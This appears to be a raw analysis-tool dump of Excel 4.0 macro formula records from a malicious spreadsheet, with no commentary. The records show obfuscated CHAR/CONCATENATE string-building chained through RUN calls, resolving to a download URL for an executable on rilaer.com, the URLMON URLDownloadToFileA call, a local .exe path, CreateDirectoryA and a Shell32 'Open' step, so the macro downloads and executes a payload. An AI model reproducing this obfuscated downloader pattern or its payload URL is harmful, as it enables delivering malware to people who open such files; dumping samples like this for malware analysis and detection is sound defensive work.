                 0006     34 FORMULA : Cell Formula - R24C203 len=12 ptgRefV R1219C89 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R29C179 len=12 ptgRefV R781C245 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R33C35 len=9 ptgRef R1284C87 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R37C65 len=9 ptgRef R1830C61 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R39C67 len=12 ptgRefV R361C158 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R48C77 len=12 ptgRefV R1956C27 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R53C224 len=9 ptgRef R1024C100 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     27 FORMULA : Cell Formula - R54C54 len=5 ptgRefV R822C118
                 "0207     56 STRING : String Value of a Formula - b'http://rilaer.com/IfAmGZIJjbwzvKNTxSPM/ixcxmzcvqi.exe'"
                 0006     34 FORMULA : Cell Formula - R78C220 len=12 ptgRefV R675C88 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R82C131 len=12 ptgRefV R1351C102 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R87C63 len=9 ptgRef R1937C14 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R117C167 len=12 ptgRefV R1571C32 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R127C94 len=12 ptgRefV R147C29 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R144C179 len=9 ptgRef R1623C241 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R165C150 len=12 ptgRefV R603C176 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R170C112 len=12 ptgRefV R179C202 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R171C112 len=9 ptgRef R1984C26 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R181C193 len=9 ptgRef R214C227 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R188C134 len=12 ptgRefV R1814C153 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R207C187 len=12 ptgRefV R1812C48 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R214C227 len=9 ptgRef R703C36 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R224C101 len=12 ptgRefV R426C31 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R245C233 len=9 ptgRef R650C158 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R248C58 len=12 ptgRefV R1696C228 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R249C58 len=9 ptgRef R1286C10 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R249C170 len=9 ptgRef R549C104 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R250C171 len=12 ptgRefV R208C235 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R253C234 len=12 ptgRefV R883C36 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R266C141 len=12 ptgRefV R1614C174 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R267C141 len=9 ptgRef R1306C135 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R276C64 len=12 ptgRefV R1105C237 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R277C64 len=9 ptgRef R1515C40 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R286C236 len=12 ptgRefV R635C45 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R287C236 len=9 ptgRef R1606C210 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R296C164 len=9 ptgRef R899C179 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R303C88 len=12 ptgRefV R346C210 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R304C88 len=9 ptgRef R1952C150 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R306C37 len=12 ptgRefV R1654C16 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R307C27 len=12 ptgRefV R920C83 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R328C13 len=9 ptgRef R937C208 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R334C2 len=9 ptgRef R828C40 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R340C90 len=12 ptgRefV R325C134 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R341C90 len=9 ptgRef R436C211 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R344C217 len=12 ptgRefV R231C87 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R345C217 len=9 ptgRef R581C52 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R352C199 len=9 ptgRef R1997C5 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     66 FORMULA : Cell Formula - R358C94 len=44 ptgRefV R29C179 ptgRefV R1290C209 ptgRefV R1644C92 ptgRefV R1261C95 ptgRefV R1504C193 ptgRefV R1024C155 ptgRefV R1863C90 ptgRefV R253C234 ptgFuncVarV args 8 func CONCATENATE (0x0150)
                 "0207     11 STRING : String Value of a Formula - b'Kernel32'"
                 0006     34 FORMULA : Cell Formula - R376C78 len=12 ptgRefV R651C227 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R394C107 len=9 ptgRef R504C102 ptgFuncVarV args 1 func RUN (0x8011)
                 0006    146 FORMULA : Cell Formula - R396C6 len=124 ptgRefV R248C58 ptgRefV R1286C10 ptgRefV R1151C212 ptgRefV R1115C225 ptgRefV R743C2 ptgRefV R1759C204 ptgRefV R688C235 ptgRefV R1344C86 ptgRefV R916C49 ptgRefV R902C229 ptgRefV R1122C163 ptgRefV R505C134 ptgRefV R531C181 ptgRefV R1912C3 ptgRefV R1159C154 ptgRefV R1255C131 ptgRefV R1863C80 ptgRefV R170C112 ptgRefV R1984C26 ptgRefV R739C238 ptgRefV R566C174 ptgRefV R836C41 ptgRefV R963C100 ptgRefV R1005C64 ptgFuncVarV args 24 func CONCATENATE (0x0150)
                 "0207     27 STRING : String Value of a Formula - b'zvKNTxSPM/ixcxmzcvqi.exe'"
                 0006     34 FORMULA : Cell Formula - R397C53 len=12 ptgRefV R890C164 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R398C53 len=9 ptgRef R636C198 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R403C136 len=9 ptgRef R583C49 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R412C226 len=9 ptgRef R1525C148 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R426C51 len=9 ptgRef R871C89 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R427C235 len=9 ptgRef R704C154 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R431C126 len=9 ptgRef R462C108 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R436C211 len=12 ptgRefV R549C62 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R437C211 len=9 ptgRef R397C53 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R439C224 len=12 ptgRefV R914C220 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R440C224 len=9 ptgRef R814C136 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R443C174 len=9 ptgRef R480C181 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R460C88 len=9 ptgRef R245C233 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R462C108 len=9 ptgRef R1625C15 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R463C84 len=9 ptgRef R394C107 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R465C157 len=9 ptgRef R1915C164 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R478C168 len=12 ptgRefV R1477C106 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R480C31 len=12 ptgRefV R1451C143 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R480C181 len=9 ptgRef R1279C75 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R485C57 len=12 ptgRefV R1952C182 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R487C51 len=12 ptgRefV R729C21 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R491C208 len=12 ptgRefV R159C180 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R495C140 len=9 ptgRef R1687C145 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R504C102 len=9 ptgRef R1113C58 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R505C134 len=12 ptgRefV R1009C195 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R506C128 len=12 ptgRefV R1303C235 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R506C134 len=9 ptgRef R531C181 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R517C97 len=9 ptgRef R1152C222 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R523C122 len=12 ptgRefV R750C165 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R523C238 len=9 ptgRef R1660C134 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R531C181 len=12 ptgRefV R383C200 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R532C181 len=9 ptgRef R1912C3 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R535C158 len=9 ptgRef R1236C177 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R549C104 len=9 ptgRef R877C161 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R554C88 len=9 ptgRef R460C88 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R561C99 len=12 ptgRefV R1991C176 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R564C57 len=12 ptgRefV R1551C1 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R566C174 len=12 ptgRefV R826C226 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R567C174 len=9 ptgRef R836C41 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R568C37 len=9 ptgRef R427C235 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R570C247 len=12 ptgRefV R347C232 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R573C148 len=12 ptgRefV R1824C4 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R579C186 len=12 ptgRefV R1679C172 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R581C52 len=12 ptgRefV R257C6 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R582C52 len=9 ptgRef R1360C159 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R583C49 len=9 ptgRef R1412C232 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R605C39 len=12 ptgRefV R1715C56 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R606C232 len=12 ptgRefV R757C89 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R636C198 len=12 ptgRefV R564C241 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R637C89 len=9 ptgRef R1126C42 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R637C198 len=9 ptgRef R1833C162 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R643C157 len=9 ptgRef R403C136 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R650C158 len=9 ptgRef R1566C169 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R654C215 len=12 ptgRefV R1119C163 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006    171 FORMULA : Cell Formula - R668C181 len=149 ptgRefV R1805C174 ptgRefV R266C141 ptgRefV R1306C135 ptgRefV R1044C37 ptgRefV R10C194 ptgRefV R1598C194 ptgRefV R1100C13 ptgRefV R1377C158 ptgRefV R303C88 ptgRefV R1952C150 ptgRefV R276C64 ptgRefV R1515C40 ptgRefV R881C106 ptgRefV R1792C121 ptgRefV R1139C39 ptgRefV R439C224 ptgRefV R814C136 ptgRefV R344C217 ptgRefV R581C52 ptgRefV R1360C159 ptgRefV R286C236 ptgRefV R1606C210 ptgRefV R1199C197 ptgRefV R340C90 ptgRefV R436C211 ptgRefV R397C53 ptgRefV R636C198 ptgRefV R1833C162 ptgRefV R1878C243 ptgFuncVarV args 29 func CONCATENATE (0x0150)
                 "0207     32 STRING : String Value of a Formula - b'http://rilaer.com/IfAmGZIJjbw'"
                 0006     31 FORMULA : Cell Formula - R670C94 len=9 ptgRef R1047C116 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R677C232 len=9 ptgRefV R1006C185 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207      9 STRING : String Value of a Formula - b'URLMON'"
                 0006     34 FORMULA : Cell Formula - R688C235 len=12 ptgRefV R531C57 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R689C235 len=9 ptgRef R1344C86 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R691C103 len=9 ptgRefV R771C38 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R702C68 len=9 ptgRef R181C193 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R702C186 len=12 ptgRefV R1772C7 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R703C36 len=9 ptgRef R1953C192 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R704C154 len=9 ptgRef R1045C42 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R707C185 len=9 ptgRef R899C143 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R717C39 len=12 ptgRefV R943C221 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     36 FORMULA : Cell Formula - R728C9 len=14 ptgRefV R1175C203 ptgRefV R691C103 ptgFuncVarV args 2 func CONCATENATE (0x0150)
                 "0207     33 STRING : String Value of a Formula - b'C:\\\\jhbtqNj\\\\IOKVYnJ\\\\KUdYCRk.exe'"
                 0006     34 FORMULA : Cell Formula - R730C237 len=12 ptgRefV R1639C56 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R739C238 len=12 ptgRefV R1135C180 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R740C141 len=9 ptgRef R1335C127 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R740C238 len=9 ptgRef R566C174 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R743C2 len=12 ptgRefV R115C231 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R744C2 len=9 ptgRef R1759C204 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R745C145 len=12 ptgRefV R108C216 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R751C114 len=9 ptgRef R1730C16 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R751C175 len=9 ptgRefV R1860C209 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207      7 STRING : String Value of a Formula - b'Open'"
                 0006     34 FORMULA : Cell Formula - R760C244 len=12 ptgRefV R634C94 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R765C248 len=12 ptgRefV R949C119 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R770C183 len=9 ptgRefV R933C49 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207     19 STRING : String Value of a Formula - b'CreateDirectoryA'"
                 0006     31 FORMULA : Cell Formula - R770C184 len=9 ptgRef R352C199 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R771C38 len=12 ptgRefV R1502C116 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R774C76 len=9 ptgRef R431C126 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R779C64 len=9 ptgRef R495C140 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R784C238 len=12 ptgRefV R1576C154 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R787C23 len=9 ptgRef R1814C63 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R790C36 len=9 ptgRef R1867C94 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R798C129 len=12 ptgRefV R1912C70 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R814C136 len=12 ptgRefV R77C160 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R815C136 len=9 ptgRef R344C217 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R819C5 len=9 ptgRef R1869C244 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     36 FORMULA : Cell Formula - R822C118 len=14 ptgRefV R668C181 ptgRefV R396C6 ptgFuncVarV args 2 func CONCATENATE (0x0150)
                 "0207     56 STRING : String Value of a Formula - b'http://rilaer.com/IfAmGZIJjbwzvKNTxSPM/ixcxmzcvqi.exe'"
                 0006     31 FORMULA : Cell Formula - R822C192 len=9 ptgRef R53C224 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R828C40 len=9 ptgRef R1597C104 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     61 FORMULA : Cell Formula - R833C30 len=39 ptgRefV R306C37 ptgRefV R1461C196 ptgRefV R1738C48 ptgRefV R570C247 ptgRefV R478C168 ptgRefV R1582C20 ptgRefV R834C100 ptgFuncVarV args 7 func CONCATENATE (0x0150)
                 "0207     10 STRING : String Value of a Formula - b'Shell32'"
                 0006     34 FORMULA : Cell Formula - R834C100 len=12 ptgRefV R1841C92 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R836C41 len=12 ptgRefV R961C88 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R836C55 len=12 ptgRefV R209C194 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R837C41 len=9 ptgRef R963C100 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R844C28 len=9 ptgRef R296C164 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R871C89 len=9 ptgRef R1876C63 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R877C161 len=9 ptgRef R10C131 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R877C225 len=12 ptgRefV R1547C213 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R881C106 len=12 ptgRefV R1696C138 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R882C106 len=9 ptgRef R1792C121 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R893C144 len=9 ptgRef R822C192 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R899C143 len=9 ptgRef R980C170 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R899C179 len=9 ptgRef R1980C24 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R902C229 len=12 ptgRefV R285C77 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R903C229 len=9 ptgRef R1122C163 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R910C189 len=12 ptgRefV R480C222 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R916C49 len=12 ptgRefV R1118C3 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R917C49 len=9 ptgRef R902C229 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R930C102 len=12 ptgRefV R177C248 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006    106 FORMULA : Cell Formula - R933C49 len=84 ptgRefV R1263C86 ptgRefV R1419C4 ptgRefV R784C238 ptgRefV R39C67 ptgRefV R1580C119 ptgRefV R654C215 ptgRefV R82C131 ptgRefV R250C171 ptgRefV R224C101 ptgRefV R1640C183 ptgRefV R1000C114 ptgRefV R1586C73 ptgRefV R1806C46 ptgRefV R1781C23 ptgRefV R1617C204 ptgRefV R979C119 ptgFuncVarV args 16 func CONCATENATE (0x0150)
                 "0207     19 STRING : String Value of a Formula - b'CreateDirectoryA'"
                 0006     31 FORMULA : Cell Formula - R937C208 len=9 ptgRef R1333C204 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R938C232 len=9 ptgRef R37C65 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R942C101 len=12 ptgRefV R776C137 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R951C24 len=9 ptgRef R328C13 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R960C165 len=9 ptgRefV R1280C212 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207     21 STRING : String Value of a Formula - b'URLDownloadToFileA'"
                 0006     34 FORMULA : Cell Formula - R963C100 len=12 ptgRefV R1126C74 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R964C100 len=9 ptgRef R1005C64 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R979C119 len=12 ptgRefV R99C29 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R980C170 len=9 ptgRef R523C238 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R987C59 len=9 ptgRefV R833C30 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207     10 STRING : String Value of a Formula - b'Shell32'"
                 0006     31 FORMULA : Cell Formula - R998C18 len=9 ptgRefV R358C94 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207     11 STRING : String Value of a Formula - b'Kernel32'"
                 0006     34 FORMULA : Cell Formula - R1000C114 len=12 ptgRefV R1013C194 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1005C64 len=9 ptgRef R1337C127 ptgFuncVarV args 1 func RUN (0x8011)
